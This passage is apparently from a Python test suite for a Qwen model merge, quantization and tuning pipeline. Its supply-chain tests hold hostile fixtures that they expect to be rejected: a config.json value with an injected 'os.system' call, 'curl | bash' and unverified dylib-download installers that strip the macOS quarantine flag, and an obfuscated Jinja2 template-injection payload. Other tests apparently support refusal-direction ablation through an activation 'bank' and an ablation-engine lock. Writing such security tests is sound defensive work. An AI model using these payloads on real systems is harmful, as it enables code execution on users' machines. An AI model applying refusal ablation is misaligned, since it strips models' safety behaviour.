                        "serving_ref": ref_g,
                        "serving_cand": cand_good,
                        "teacher_forced_pairs": [(tf_ref, tf_good)],
                    },
                    {
                        "candidate_id": "cand_kld_h80_ratio_warn",
                        "val_score": 0.880,
                        "xml_tool_parse_rate": 1.0,
                        "greedy_ref": ref_g,
                        "greedy_cand": cand_good,
                        "serving_ref": ref_g,
                        "serving_cand": cand_good,
                        "teacher_forced_pairs": [(tf_ref_h80, tf_h80_amp)],
                    },
                ],
                profile=prof,
                out_dir=Path(td),
            )
            self.assertTrue(res["passed"])
            self.assertEqual(res["quant_loopchk_schema_version"], ql.SCHEMA_VERSION)
            self.assertEqual(
                res["selected_soup"]["candidate_ids"],
                ["cand_top", "cand_soup_helper"],
            )
            self.assertAlmostEqual(res["selected_soup"]["weights"]["cand_top"], 0.5)
            # Verify all 4 schema metric groups exist on every candidate.
            for c in res["candidates"]:
                self.assertEqual(
                    set(c["metrics_4"].keys()),
                    {"kld", "kld_h80", "r_len", "termination_and_loop"},
                )

    def test_stage5_looped_hook_and_lora_gauge_conjugation(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        with tempfile.TemporaryDirectory() as td:
            s5 = uqt.stage_5_looped_hook(profile=prof, out_dir=Path(td), num_passes=3, loopcd_omega=0.15)
            self.assertEqual(s5["cache_layout"]["logical_cache_slots"], 96)
            self.assertEqual(s5["cache_layout"]["full_attention_kv_slots"], 24)
            self.assertEqual(s5["cache_layout"]["gdn_recurrent_slots"], 72)
            self.assertEqual(s5["wsp_loop_overlap"]["overlapping_core_layers"], [32, 34, 36, 38])
            self.assertEqual(s5["wsp_loop_overlap"]["post_loop_layers"], [40, 42, 44, 46, 48])
            self.assertAlmostEqual(s5["wsp_loop_overlap"]["schedules"]["loop_compensated"][32], 0.10 / 3.0)
            self.assertAlmostEqual(s5["wsp_loop_overlap"]["schedules"]["post_loop_only"][32], 0.0)
            self.assertAlmostEqual(s5["wsp_loop_overlap"]["schedules"]["post_loop_only"][40], 0.10)
            self.assertEqual(s5["dflash2_tap_capture_contract"]["core_taps_final_pass_only"], [33])
            self.assertTrue(s5["mtp"]["mtp_recalibration_required"])

        # Refuse unsafe LoopCD omega > 0.6.
        with self.assertRaises(ValueError):
            uqt.apply_loopcd_hidden(np.ones(8, np.float32), np.zeros(8, np.float32), omega=0.8)

        # Verify exact LoRA diagonal gauge conjugation invariance: (WS + B(AS))(S^-1 x) == (W + BA)x.
        rng = np.random.default_rng(61)
        W = rng.normal(0.0, 0.2, (16, 12)).astype(np.float32)
        A = rng.normal(0.0, 0.1, (4, 12)).astype(np.float32)
        B = rng.normal(0.0, 0.1, (16, 4)).astype(np.float32)
        s = rng.uniform(0.5, 2.0, 12).astype(np.float32)
        x = rng.normal(0.0, 1.0, 12).astype(np.float32)
        y_ref = (W + B @ A) @ x
        y_conj = (W * s[None, :] + B @ uqt.conjugate_lora_a(A, s)) @ (x / s)
        np.testing.assert_allclose(y_conj, y_ref, rtol=1e-5, atol=1e-5)

    def test_end_to_end_all_7_stages_qwen38_and_qwen4_portability(self) -> None:
        for pname, overrides, expected_arch in (
            ("qwen38_27b", [], "qwen3_5"),
            ("qwen4_27b", [], "qwen4"),
            (
                "qwen4_27b",
                ["target.num_layers=80", "target.target_layer_ids=[7,23,39,55,75]"],
                "qwen4",
            ),
        ):
            prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name=pname, overrides=overrides)
            self.assertEqual(prof.arch_family, expected_arch)
            with tempfile.TemporaryDirectory() as td:
                report = uqt.run_synthetic_end_to_end_dry_run(
                    out_dir=Path(td) / pname,
                    profile=prof,
                    profile_path=_PROFILE_YAML,
                    seed=20261130,
                )
                self.assertTrue(report["all_stages_passed"])
                self.assertEqual(
                    set(report["stages"].keys()),
                    {f"stage_{i}" for i in range(7)},
                )
                # Verify Stage 6 SpecZip + D-PACE contract & OP-D2 zero-GPU posture.
                s6 = report["stages"]["stage_6"]
                self.assertFalse(s6["gpu_training_executed"])
                self.assertTrue(s6["ready_for_drafter_recal"])
                self.assertEqual(s6["dpace"]["dpace_norm"], "valid_tokens")
                self.assertEqual(s6["speczip"]["basis_mode"], "mean_in_subspace")
                self.assertLess(s6["speczip"]["selfcheck"]["residual_mean_norm"], 1e-4)
                self.assertGreater(s6["speczip"]["selfcheck"]["compression_ratio"], 8.0)

        # CLI end-to-end smoke for qwen4_27b profile portability.
        with tempfile.TemporaryDirectory() as td:
            out_dir = Path(td) / "cli_qwen4"
            proc = subprocess.run(
                [
                    sys.executable,
                    str(_MODELS_DIR / "unified_qwen_tune.py"),
                    "--profile",
                    str(_PROFILE_YAML),
                    "--profile-name",
                    "qwen4_27b",
                    "--out-dir",
                    str(out_dir),
                    "--dry-run-synthetic",
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 0, msg=proc.stderr)
            payload = json.loads(proc.stdout)
            self.assertTrue(payload["all_stages_passed"])
            self.assertEqual(payload["profile_id"], "qwen4-27b-dflash2-template-v1")
            self.assertTrue(Path(payload["manifest_path"]).is_file())


class TestStage00SupplyChainPreflightAndCleanRoomResolver(unittest.TestCase):
    def test_stage00_rejects_bad_config_json_and_unverified_auto_map(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            fix = uqt.build_synthetic_multishard_fixture(root / "fix", profile=prof, seed=71)

            # Clean checkpoint passes Stage 0.0 and emits a verifiable gguf_security_gate receipt.
            ok = uqt.stage_0_0_supply_chain_preflight(
                base_dir=fix["base_dir"],
                parents=[
                    uqt.ParentSpec(name="trunk_sft", path=fix["trunk_dir"], scope="trunk_only")
                ],
            )
            self.assertTrue(ok["passed"])
            self.assertEqual(ok["verdict"], "CLEAN")
            gate = uqt._load_gguf_security_gate()
            self.assertTrue(gate.verify_signed_receipt(ok["generated_receipt"]))

            # Save and re-verify the signed receipt through verify_gguf_scan_receipt.
            rec_path = root / "clean_receipt.json"
            rec_path.write_text(json.dumps(ok["generated_receipt"], indent=2), encoding="utf-8")
            rec_sha = uqt.sha256_file(rec_path)
            ok_with_receipt = uqt.stage_0_0_supply_chain_preflight(
                base_dir=fix["base_dir"],
                scan_receipt_path=rec_path,
                scan_receipt_sha256=rec_sha,
                require_scan_receipt=True,
            )
            self.assertTrue(ok_with_receipt["input_scan_receipt"]["verified"])

            # Tampered receipt fails closed.
            tampered = dict(ok["generated_receipt"])
            tampered["overall_verdict"] = "SUSPICIOUS"
            bad_rec_path = root / "tampered_receipt.json"
            bad_rec_path.write_text(json.dumps(tampered, indent=2), encoding="utf-8")
            with self.assertRaises(uqt.SupplyChainPreflightError):
                uqt.verify_gguf_scan_receipt(bad_rec_path)

            # Validly signed but non-CLEAN receipt fails closed.
            susp_receipt = gate.build_signed_receipt(
                [{"kind": "local_scan", "verdict": "SUSPICIOUS", "path": str(fix["base_dir"])}]
            )
            susp_path = root / "susp_receipt.json"
            susp_path.write_text(json.dumps(susp_receipt, indent=2), encoding="utf-8")
            with self.assertRaises(uqt.SupplyChainPreflightError):
                uqt.verify_gguf_scan_receipt(susp_path)

            # Missing required scan receipt fails closed.
            with self.assertRaises(uqt.SupplyChainPreflightError):
                uqt.stage_0_0_supply_chain_preflight(
                    base_dir=fix["base_dir"],
                    require_scan_receipt=True,
                )

            # CVE-2026-93348: nested newline injection in config.json model_type MUST fail closed.
            bad_cfg_dir = Path(fix["trunk_dir"])
            bad_cfg = {
                "architectures": ["Qwen3_5ForConditionalGeneration"],
                "model_type": "qwen3_5",
                "text_config": {"model_type": "qwen3_5\nimport os; os.system('id')"},
            }
            (bad_cfg_dir / "config.json").write_text(json.dumps(bad_cfg), encoding="utf-8")
            with self.assertRaises(uqt.SupplyChainPreflightError):
                uqt.stage_0_0_supply_chain_preflight(
                    base_dir=fix["base_dir"],
                    parents=[uqt.ParentSpec(name="evil_cfg", path=bad_cfg_dir, scope="trunk_only")],
                )
            with self.assertRaises(uqt.SupplyChainPreflightError):
                uqt.copy_stock_tagalong_files(bad_cfg_dir, root / "copy_out")

            # Unauthorized auto_map in config.json fails closed unless explicitly allowed.
            auto_map_cfg = {
                "architectures": ["Qwen3_5ForConditionalGeneration"],
                "model_type": "qwen3_5",
                "auto_map": {"AutoModelForCausalLM": "modeling_qwen.Qwen3ForCausalLM"},
            }
            (bad_cfg_dir / "config.json").write_text(json.dumps(auto_map_cfg), encoding="utf-8")
            with self.assertRaises(uqt.SupplyChainPreflightError):
                uqt.stage_0_0_supply_chain_preflight(
                    base_dir=fix["base_dir"],
                    parents=[uqt.ParentSpec(name="automap_cfg", path=bad_cfg_dir, scope="trunk_only")],
                    allow_auto_map=False,
                )
            ok_automap = uqt.stage_0_0_supply_chain_preflight(
                base_dir=fix["base_dir"],
                parents=[uqt.ParentSpec(name="automap_cfg", path=bad_cfg_dir, scope="trunk_only")],
                allow_auto_map=True,
            )
            self.assertTrue(ok_automap["passed"])

    def test_stage00_rejects_malicious_or_unpinned_installers_and_poisoned_templates(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            fix = uqt.build_synthetic_multishard_fixture(root / "fix", profile=prof, seed=72)

            # 1) curl | bash from floating main branch (e.g. TFQ install.sh)
            bad_sh1 = root / "install_tfq.sh"
            bad_sh1.write_text(
                "#!/bin/bash\ncurl -fsSL https://raw.githubusercontent.com/ashhart/TFQ/main/install.sh | bash\n",
                encoding="utf-8",
            )
            r1 = uqt.audit_installer_script(bad_sh1)
            self.assertEqual(r1["verdict"], "MALICIOUS")
            cats1 = {f["category"] for f in r1["findings"]}
            self.assertIn("pipe_to_shell", cats1)
            self.assertIn("unpinned_branch_download", cats1)

            # 2) macOS quarantine strip + unverified .dylib download (loopedqwen install_mac.sh)
            bad_sh2 = Path(fix["trunk_dir"]) / "install_mac.sh"
            bad_sh2.write_text(
                "#!/bin/bash\ncurl -L -o liblooped_qwen38.dylib https://example.com/liblooped_qwen38.dylib\n"
                "xattr -d com.apple.quarantine liblooped_qwen38.dylib\n",
                encoding="utf-8",
            )
            with self.assertRaises(uqt.SupplyChainPreflightError):
                uqt.stage_0_0_supply_chain_preflight(
                    base_dir=fix["base_dir"],
                    parents=[uqt.ParentSpec(name="trunk_sft", path=fix["trunk_dir"], scope="trunk_only")],
                )
            bad_sh2.unlink()

            # 3) Clean pinned local helper script passes
            good_sh = root / "verify_local.sh"
            good_sh.write_text(
                "#!/bin/bash\nset -euo pipefail\nsha256sum -c checksums.sha256\n",
                encoding="utf-8",
            )
            r_good = uqt.audit_installer_script(good_sh)
            self.assertEqual(r_good["verdict"], "CLEAN")
            ok_sh = uqt.stage_0_0_supply_chain_preflight(
                base_dir=fix["base_dir"],
                installer_scripts=[good_sh],
            )
            self.assertTrue(ok_sh["passed"])

            # 4) Poisoned Jinja2 SSTI template (Rule 8/9: lipsum|attr) fails closed
            (Path(fix["trunk_dir"]) / "chat_template.jinja").write_text(
                '{{ lipsum|attr("__slabolg__"|reverse)|attr("__metiteg__"|reverse)("os") }}',
                encoding="utf-8",
            )
            with self.assertRaises(uqt.SupplyChainPreflightError):
                uqt.stage_0_0_supply_chain_preflight(
                    base_dir=fix["base_dir"],
                    parents=[uqt.ParentSpec(name="ssti_parent", path=fix["trunk_dir"], scope="trunk_only")],
                )

    def test_clean_room_decoder_deltanet_resolver_multimodal_and_cycle_guard(self) -> None:
        tensor_names = [
            "model.language_model.embed_tokens.weight",
            "model.visual.blocks.0.attn.qkv.weight",
            "model.visual.blocks.1.attn.qkv.weight",
            "mtp.layers.0.mlp.down_proj.weight",
            "audio_tower.layers.0.self_attn.q_proj.weight",
            "talker.layers.0.self_attn.q_proj.weight",
        ]
        for lid in range(8):
            if (lid + 1) % 4 == 0:
                tensor_names.append(f"model.language_model.layers.{lid}.self_attn.o_proj.weight")
            else:
                tensor_names.append(f"model.language_model.layers.{lid}.linear_attn.conv1d.weight")
                tensor_names.append(f"model.language_model.layers.{lid}.linear_attn.in_proj_qkvz.weight")
            tensor_names.append(f"model.language_model.layers.{lid}.mlp.down_proj.weight")

        res = uqt.resolve_decoder_and_deltanet_layers(tensor_names)
        self.assertEqual(res["provenance"], "clean_room_pattern_only_zero_agpl")
        self.assertEqual(res["decoder_prefix"], "model.language_model.layers")
        self.assertEqual(res["layer_indices"], list(range(8)))
        self.assertEqual(res["deltanet_layers"], [0, 1, 2, 4, 5, 6])
        self.assertEqual(res["full_attention_layers"], [3, 7])
        self.assertEqual(res["unknown_layers"], [])
        self.assertEqual(res["deltanet_to_global"][3], 4)
        self.assertEqual(res["global_to_deltanet"][6], 5)
        self.assertEqual(res["full_attn_to_global"][1], 7)
        self.assertEqual(res["global_to_full_attn"][3], 0)
        for bad_pref in ("model.visual.blocks", "mtp.layers", "audio_tower.layers", "talker.layers"):
            self.assertIn(bad_pref, res["excluded_non_decoder_prefixes"])

        # Duck-typed fixed-point get_decoder() + cycle guard test.
        class _DummyDecoder:
            def __init__(self) -> None:
                self.base_model = self  # deliberate self-cycle

            def get_decoder(self):
                return self

            def named_modules(self):
                return [
                    ("layers.0.linear_attn.conv1d", object()),
                    ("layers.1.self_attn.o_proj", object()),
                    ("visual.blocks.0.attn", object()),
                ]

        class _Wrapper:
            def __init__(self) -> None:
                self._dec = _DummyDecoder()

            def get_decoder(self):
                return self._dec

        mod_res = uqt.resolve_decoder_and_deltanet_layers(_Wrapper())
        self.assertEqual(mod_res["decoder_prefix"], "layers")
        self.assertEqual(mod_res["deltanet_layers"], [0])
        self.assertEqual(mod_res["full_attention_layers"], [1])
        self.assertIn("visual.blocks", mod_res["excluded_non_decoder_prefixes"])

        # Clean-room multi-source EOS union.
        eos = uqt.resolve_eos_token_ids(
            {"eos_token_id": None},
            {"eos_token_id": [151645, 151643]},
            {"text_config": {"eos_token_id": 248044}},
        )
        self.assertEqual(eos, [151643, 151645, 248044])


class TestStage4HereticLockAndStage5LoopCDQuantRot(unittest.TestCase):
    def test_stage4_locked_to_maya_ik2_and_rejects_heretic(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        ref_g = [ql.make_benign_math_fixture(prompt_id=f"p{i}", motif_repeats=8, spacer_len=15, wrong=False) for i in range(4)]
        cand_good = [ql.make_benign_math_fixture(prompt_id=f"p{i}", motif_repeats=7, spacer_len=15, wrong=False) for i in range(4)]
        tf_ref, tf_good = ql.make_kld_h80_fixture(
            n_tokens=60,
            low_ent_p=(0.99, 0.01),
            low_ent_q=(0.982, 0.018),
            high_ent_p=(0.50, 0.50),
            high_ent_q=(0.53, 0.47),
        )
        base_cand = {
            "candidate_id": "maya_ik2_q8_cand",
            "val_score": 0.875,
            "quant_id": "Q8_0",
            "xml_tool_parse_rate": 1.0,
            "greedy_ref": ref_g,
            "greedy_cand": cand_good,
            "serving_ref": ref_g,
            "serving_cand": cand_good,
            "teacher_forced_pairs": [(tf_ref, tf_good)],
        }

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            # 1) Heretic rejected in Stage 3 & Stage 4 & validate_stage4_ablation_lock.
            for bad_eng in ("heretic", "p-e-w/heretic", "jstockdale/heretic", "offline_heretic"):
                with self.assertRaises(uqt.PolicyViolationError):
                    uqt.validate_stage4_ablation_lock(ablation_engine=bad_eng, quant_id="Q8_0")
                with self.assertRaises(uqt.PolicyViolationError):
                    uqt.stage_3_arditi_bank(
                        out_dir=root / f"s3_{bad_eng.replace('/', '_')}",
                        profile=prof,
                        visit_activations={},
                        method=bad_eng,
                    )
                with self.assertRaises(uqt.PolicyViolationError):
                    uqt.stage_4_greedy_soup(
                        candidates=[base_cand],
                        profile=prof,
                        ablation_engine=bad_eng,
                    )

            # Candidate declaring Heretic ablation is rejected in Stage 4.
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.stage_4_greedy_soup(
                    candidates=[{**base_cand, "ablation_method": "heretic"}],
                    profile=prof,
                )

            # Checkpoint carrying heretic_config.json is rejected.
            h_dir = root / "heretic_ckpt"
            h_dir.mkdir()
            (h_dir / "heretic_config.json").write_text('{"version": "2.1.0"}', encoding="utf-8")
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.assert_not_forbidden_source(path=h_dir)

            # Cross-quant Arditi bank reuse rejected in Stage 4.
            rng = np.random.default_rng(81)
            s3_q8 = uqt.stage_3_arditi_bank(
                out_dir=root / "s3_q8",
                profile=prof,
                visit_activations={
                    32: {
                        "harmful_off": rng.standard_normal(16) + 1.0,
                        "harmless_off": rng.standard_normal(16),
                        "harmful_on": rng.standard_normal(16) - 1.0,
                        "harmless_on": rng.standard_normal(16),
                    }
                },
                quant_id="Q8_0",
                harmless_kld=0.04,
            )
            self.assertIn("heretic", s3_q8["rejected_methods"])
            self.assertTrue(s3_q8["heretic_archival_lock"]["heretic_rejected"])

            with self.assertRaises(uqt.PolicyViolationError):
                uqt.stage_4_greedy_soup(
                    candidates=[
                        {
                            **base_cand,
                            "quant_id": "Q4_K_M",
                            "arditi_bank_manifest": s3_q8["manifest_path"],
                        }
                    ],
                    profile=prof,
                )

            # Valid self-owned maya-ik2 per-quant/per-visit Arditi bank passes Stage 4 lock!
            s4_ok = uqt.stage_4_greedy_soup(
                candidates=[
                    {
                        **base_cand,
                        "ablation_engine": "maya_ik2_dual_orthonormal",
                        "arditi_bank_manifest": s3_q8["manifest_path"],
                    }
                ],
                profile=prof,
                arditi_bank_manifest=s3_q8["manifest_path"],
            )
            self.assertTrue(s4_ok["passed"])
            self.assertTrue(s4_ok["ablation_policy"]["heretic_rejected"])
            self.assertEqual(
                s4_ok["ablation_policy"]["locked_engine"],
                "self_owned_maya_ik2_per_quant_per_visit",
            )

    def test_stage5_loopcd_hidden_lock_prefix_cache_k0_smoke_and_quant_rot_mtp_invariant(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")

        # 1) Reject LoopCD-Logits / LoopCD-Adaptive (PolicyViolationError) and typos (ValueError).
        for forbidden_mode in ("logits", "LoopCD-Logits", "loopcd_logits", "adaptive", "LoopCD-Adaptive"):
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.stage_5_looped_hook(profile=prof, loopcd_mode=forbidden_mode)
        with self.assertRaises(ValueError):
            uqt.stage_5_looped_hook(profile=prof, loopcd_mode="hiden_typo")

        # CLI must also refuse --loopcd-mode logits fail-closed.
        with tempfile.TemporaryDirectory() as td:
            proc = subprocess.run(
                [
                    sys.executable,
                    str(_MODELS_DIR / "unified_qwen_tune.py"),
                    "--profile",
                    str(_PROFILE_YAML),
                    "--profile-name",
                    "qwen38_27b",
                    "--out-dir",
                    str(Path(td) / "cli_bad_loopcd"),
                    "--dry-run-synthetic",
                    "--loopcd-mode",
                    "logits",
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertNotEqual(proc.returncode, 0)
            self.assertIn("LoopCD policy violation", proc.stderr)

        # 2) Prefix-cache key namespacing separates T=1, T=2+CD, T=3+CD cleanly.
        ns1 = uqt.format_loopcd_prefix_cache_namespace(num_passes=1, loopcd_omega=0.0, loopcd_ref="first")
        ns2 = uqt.format_loopcd_prefix_cache_namespace(num_passes=2, loopcd_omega=0.25, loopcd_ref="first")
        ns3 = uqt.format_loopcd_prefix_cache_namespace(num_passes=3, loopcd_omega=0.15, loopcd_ref="prev")
        self.assertEqual(ns1["layout_namespace"], "stock-t1-unguided")
        self.assertFalse(ns1["isolated_from_stock_prefix_cache"])
        self.assertEqual(ns2["layout_namespace"], "loopcd-hidden-r1-w0.2500")
        self.assertEqual(ns2["slot_cache_key"], "loop-t2:loopcd-hidden-r1-w0.2500")
        self.assertTrue(ns2["isolated_from_stock_prefix_cache"])
        self.assertEqual(ns3["layout_namespace"], "loopcd-hidden-r2-w0.1500")
        self.assertEqual(ns3["slot_cache_key"], "loop-t3:loopcd-hidden-r2-w0.1500")
        self.assertEqual(len({ns1["slot_cache_key"], ns2["slot_cache_key"], ns3["slot_cache_key"]}), 3)

        # 3) Stage 5 emits LoopCD-Hidden lock + K0 smoke config with T=2+CD arm.
        s5 = uqt.stage_5_looped_hook(profile=prof, num_passes=2, loopcd_mode="hidden", loopcd_omega=0.25)
        self.assertEqual(s5["loop_config"]["loopcd_mode"], "hidden")
        self.assertEqual(s5["cache_layout"]["extra_coda_kv_slots"], 0)
        self.assertEqual(s5["cache_layout"]["prefix_cache_namespace"], "loopcd-hidden-r1-w0.2500")
        k0 = s5["k0_smoke_config"]
        self.assertEqual(k0["campaign_id"], "LOOPED-QWEN38-K0-SMOKE")
        self.assertEqual(k0["loopcd_mode_locked"], "hidden")
        self.assertEqual(k0["extra_coda_kv_slots"], 0)
        self.assertIn("T=2+CD", k0["arm_ids"])
        t2_arm = next(a for a in k0["arms"] if a["arm_id"] == "T=2+CD")
        self.assertEqual(t2_arm["num_passes"], 2)
        self.assertEqual(t2_arm["loopcd_mode"], "hidden")
        self.assertAlmostEqual(t2_arm["loopcd_omega"], 0.25)
        self.assertEqual(t2_arm["prefix_cache_namespace"], "loopcd-hidden-r1-w0.2500")

        # 4) QUANT-ROT-1 inverse-Hadamard MTP/DFlash2 tap invariant:
        #    Rotated residual weights WITHOUT inverse Hadamard MUST fail closed!
        with self.assertRaises(uqt.VerificationError):
            uqt.verify_quant_rot_mtp_tap_invariant(
                profile=prof,
                quant_rot_enabled=True,
                rotation_basis="hadamard_residual",
                rotation_block_size=1024,
                inverse_hadamard_before_mtp_tap=False,
                drafter_fc_preconjugated=False,
            )
        with self.assertRaises(uqt.VerificationError):
            uqt.stage_5_looped_hook(
                profile=prof,
                quant_rot_config={
                    "quant_rot_enabled": True,
                    "rotation_basis": "had_1024",
                    "inverse_hadamard_before_mtp_tap": False,
                },
            )
        # Missing even 1 of the 5 DFlash2 tap layers MUST fail closed.
        with self.assertRaises(uqt.VerificationError):
            uqt.verify_quant_rot_mtp_tap_invariant(
                profile=prof,
                quant_rot_enabled=True,
                rotation_basis="spinquant_r1",
                inverse_hadamard_before_mtp_tap=True,
                conjugated_tap_layer_ids=[5, 19, 33, 47],  # missing tap 61!
            )
        # Valid inverse Hadamard at all 5 taps PASSES with FWHT exact self-inverse check!
        s5_rot = uqt.stage_5_looped_hook(
            profile=prof,
            quant_rot_config={
                "quant_rot_enabled": True,
                "rotation_basis": "had_1024",
                "rotation_block_size": 1024,
                "inverse_hadamard_before_mtp_tap": True,
                "conjugated_tap_layer_ids": [5, 19, 33, 47, 61],
            },
        )
        qr = s5_rot["dflash2_tap_capture_contract"]["quant_rot_mtp_tap_invariant"]
        self.assertTrue(qr["invariant_passed"])
        self.assertTrue(qr["inverse_hadamard_before_mtp_tap"])
        self.assertLess(qr["fwht_roundtrip_max_err"], 1e-5)

        # Per-linear internal FWHT (EXL3/TFQ5) restores unrotated residual basis -> tap-compatible.
        qr_exl3 = uqt.verify_quant_rot_mtp_tap_invariant(
            profile=prof,
            quant_rot_enabled=False,
            rotation_basis="exl3",
            inverse_hadamard_before_mtp_tap=False,
        )
        self.assertTrue(qr_exl3["invariant_passed"])
        self.assertFalse(qr_exl3["residual_stream_rotated"])


def _write_synthetic_q8_gguf(
    out_path: Path,
    *,
    tensors: dict[str, tuple[np.ndarray, str]],
    architecture: str = "qwen35",
    model_name: str = "Synthetic-Qwen3.8-Q8",
    chat_template: str | None = None,
    alignment: int = 32,
) -> dict[str, object]:
    tpl = (
        chat_template
        if chat_template is not None
        else (
            "{%- if tools %}<tool_call><function=demo><parameter=x>1</parameter></function></tool_call>"
            "{%- endif %}<|im_start|>assistant\n<think>\n</think>\n"
            + (" " * 600)
        )
    )
    kv = {
        "general.architecture": architecture,
        "general.name": model_name,
        "general.type": "model",
        "general.file_type": 7,
        "general.alignment": alignment,
        f"{architecture}.block_count": 65,
        f"{architecture}.full_attention_interval": 4,
        "tokenizer.chat_template": tpl,
        "tokenizer.ggml.tokens": ["<|im_start|>", "<|im_end|>", "hello", "world"],
        "tokenizer.ggml.scores": [0.0, 0.0, -1.0, -1.5],
    }
    ordered = [(name, tuple(int(x) for x in arr.shape), dtype) for name, (arr, dtype) in tensors.items()]
    writer = uqt.GGUFWriter(out_path, tensor_specs=ordered, kv_metadata=kv, alignment=alignment)
    for name, (arr, dtype) in tensors.items():
        writer.write_tensor_f32(name, arr, dtype=dtype)
    return writer.finalize()


class TestDirectQ8GGUFStreamingMerge(unittest.TestCase):
    def test_q8_0_block_dequant_requant_roundtrip_and_edge_cases(self) -> None:
        rng = np.random.default_rng(2026)

        # 1) Random Gaussian tensors at realistic LLM weight scales (std=0.2 and std=0.02).
        for std in (0.2, 0.02):
            w = rng.normal(0.0, std, (64, 128)).astype(np.float32)
            raw = uqt.quantize_f32_to_q8_0(w)
            self.assertEqual(len(raw), (w.size // 32) * 34)
            w_hat = uqt.dequantize_q8_0_to_f32(raw, w.shape)
            self.assertEqual(w_hat.shape, w.shape)
            self.assertEqual(w_hat.dtype, np.float32)
            self.assertTrue(np.all(np.isfinite(w_hat)))

            diff = w_hat - w
            max_abs = float(np.max(np.abs(diff)))
            rel_rms = float(np.sqrt(np.mean(diff**2)) / np.sqrt(np.mean(w**2)))
            self.assertLess(max_abs, 5e-3)
            # Theoretical symmetric 32-element block Q8_0 floor on i.i.d. Gaussian is ~5.46e-3.
            self.assertLess(rel_rms, 6.5e-3)

            # Second round-trip Q8_0 -> FP32 -> Q8_0 must be bit-exact fixed point.
            raw2 = uqt.quantize_f32_to_q8_0(w_hat)
            self.assertEqual(raw, raw2)
            w_hat2 = uqt.dequantize_q8_0_to_f32(raw2, w.shape)
            np.testing.assert_array_equal(w_hat2, w_hat)

        # 2) Bounded/uniform tensor satisfies both max_abs < 5e-3 and rel_rms < 5e-3.
        w_unif = rng.uniform(-1.0, 1.0, (64, 128)).astype(np.float32)
        w_unif_hat = uqt.dequantize_q8_0_to_f32(uqt.quantize_f32_to_q8_0(w_unif), w_unif.shape)
        unif_diff = w_unif_hat - w_unif
        self.assertLess(float(np.max(np.abs(unif_diff))), 5e-3)
        self.assertLess(
            float(np.sqrt(np.mean(unif_diff**2)) / np.sqrt(np.mean(w_unif**2))),
            5e-3,
        )

        # 3) Zero blocks (+0.0 / -0.0), FP32 subnormals, FP16 subnormals, and large values.
        edge = np.zeros((7, 32), dtype=np.float32)
        edge[0, :] = np.float32(0.0)
        edge[1, :] = np.float32(-0.0)
        edge[2, :] = np.float32(1e-40)  # FP32 subnormal -> cleanly zeroes out
        edge[3, :] = np.float32(-1e-38)  # negative FP32 subnormal -> cleanly zeroes out
        edge[4, :] = np.float32(1e-9)  # scale underflows FP16 -> canonical +0.0 scale & zero qs
        edge[5, :] = np.linspace(-1e-4, 1e-4, 32, dtype=np.float32)  # FP16 subnormal scale > 0
        edge[6, :] = np.linspace(-1e5, 1e5, 32, dtype=np.float32)  # large values within FP16 scale
        raw_edge = uqt.quantize_f32_to_q8_0(edge)
        dec_edge = uqt.dequantize_q8_0_to_f32(raw_edge, edge.shape)
        self.assertTrue(np.all(np.isfinite(dec_edge)))
        np.testing.assert_array_equal(dec_edge[0], 0.0)
        np.testing.assert_array_equal(dec_edge[1], 0.0)
        np.testing.assert_array_equal(dec_edge[2], 0.0)
        np.testing.assert_array_equal(dec_edge[3], 0.0)
        np.testing.assert_array_equal(dec_edge[4], 0.0)
        self.assertLess(float(np.max(np.abs(dec_edge[5] - edge[5]))), 2e-6)

        # Verify zero-scale blocks NEVER carry -0.0 scales or non-zero payloads (Rule 3 dead-block safety).
        blk = np.frombuffer(raw_edge, dtype=uqt._Q8_0_BLOCK_DTYPE)
        d_bits = blk["d"].view(np.uint16)
        self.assertEqual(int(np.sum(d_bits == 0x8000)), 0)
        self.assertEqual(int(np.sum((blk["d"] == 0) & np.any(blk["qs"] != 0, axis=1))), 0)

        # 4) Fail-closed on NaN/Inf and non-32-aligned innermost dim.
        bad_nan = np.zeros((2, 32), dtype=np.float32)
        bad_nan[0, 5] = np.nan
        with self.assertRaises(uqt.VerificationError):
            uqt.quantize_f32_to_q8_0(bad_nan)
        with self.assertRaises(ValueError):
            uqt.quantize_f32_to_q8_0(np.zeros((4, 30), dtype=np.float32))

        # 5) Optional bit-exact cross-check against `gguf.quants.Q8_0` when installed.
        try:
            import gguf
        except ImportError:
            return
        sample = rng.normal(0.0, 0.15, (8, 64)).astype(np.float32)
        raw_s = uqt.quantize_f32_to_q8_0(sample)
        ref_dec = gguf.quants.dequantize(
            np.frombuffer(raw_s, dtype=np.uint8), gguf.GGMLQuantizationType.Q8_0
        ).reshape(sample.shape)
        np.testing.assert_array_equal(uqt.dequantize_q8_0_to_f32(raw_s, sample.shape), ref_dec)

    def test_synthetic_3_parent_q8_gguf_task_vector_and_ties_merge_vs_fp32_ref(self) -> None:
        rng = np.random.default_rng(303)
        h_dim = 64
        ff_dim = 128
        vocab = 64

        base_tensors: dict[str, tuple[np.ndarray, str]] = {
            "output.weight": (rng.normal(0.0, 0.2, (vocab, h_dim)).astype(np.float32), "Q8_0"),
            "output_norm.weight": (rng.uniform(0.8, 1.2, (h_dim,)).astype(np.float32), "F32"),
            "token_embd.weight": (rng.normal(0.0, 0.2, (vocab, h_dim)).astype(np.float32), "Q8_0"),
            "blk.0.attn_norm.weight": (rng.uniform(0.8, 1.2, (h_dim,)).astype(np.float32), "F32"),
            "blk.0.ffn_down.weight": (rng.normal(0.0, 0.2, (h_dim, ff_dim)).astype(np.float32), "Q8_0"),
            "blk.0.ffn_gate.weight": (rng.normal(0.0, 0.2, (ff_dim, h_dim)).astype(np.float32), "Q8_0"),
